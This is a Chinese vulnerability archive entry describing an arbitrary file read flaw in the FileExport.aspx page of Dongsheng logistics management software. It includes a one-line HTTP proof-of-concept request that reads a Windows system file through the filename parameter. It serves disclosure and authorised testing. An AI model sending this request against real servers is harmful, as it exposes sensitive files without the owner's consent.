---
title: 东胜物流软件 FileExport.aspx 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: 东胜
product: 东胜物流管理软件
published: '2025-07-20'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9698.html
biupoc_url: https://poc.biu.life/ti/8NH4J4avOiYHuIwlBwT0RdsIj1AzdIar7yYjrR7c3eF5965_bghvwnIqIAdLfrZ2lTIs8Wiy0V8V8846VwXL7wlnOR1nbnYkwcsJFRjtkJHStcQBqSI
references:
- https://www.gm7.org/archives/28249
- https://ddpoc.com/DVB-2025-9698.html
- https://cn-sec.com/archives/4890736.html
- https://github.com/LJY00008888/-POC/tree/main/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6%20FileExport.aspx%20%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://zone.ci/e/tags/?tagname=fileexport.aspx
- https://cn-sec.com/archives/tag/fileexport-aspx
- https://nosec.org/m/share/5900.html
- https://www.gm7.org/archives/32778
---

# 东胜物流软件 FileExport.aspx 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8NH4J4avOiYHuIwlBwT0RdsIj1AzdIar7yYjrR7c3eF5965_bghvwnIqIAdLfrZ2lTIs8Wiy0V8V8846VwXL7wlnOR1nbnYkwcsJFRjtkJHStcQBqSI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：东胜物流管理软件
- **收录日期**：2025-07-20
- **PoC 状态**：Public

## 描述

东胜物流软件 FileExport.aspx 存在任意文件读取漏洞，攻击者可获取系统内部敏感文件内容，造成信息泄露。

## PoC

```http
GET /Reports/FileExport.aspx?filename=C:/Windows/win.ini HTTP/1.1
```

独立文件：[`pocs/2025/2025_东胜物流软件-fileexport-aspx-任意文件读取漏洞.http`](../../pocs/2025/2025_东胜物流软件-fileexport-aspx-任意文件读取漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9698.html
- https://www.gm7.org/archives/28249
- https://ddpoc.com/DVB-2025-9698.html
- https://cn-sec.com/archives/4890736.html
- https://github.com/LJY00008888/-POC/tree/main/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6%20FileExport.aspx%20%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://zone.ci/e/tags/?tagname=fileexport.aspx
- https://cn-sec.com/archives/tag/fileexport-aspx
- https://nosec.org/m/share/5900.html
- https://www.gm7.org/archives/32778
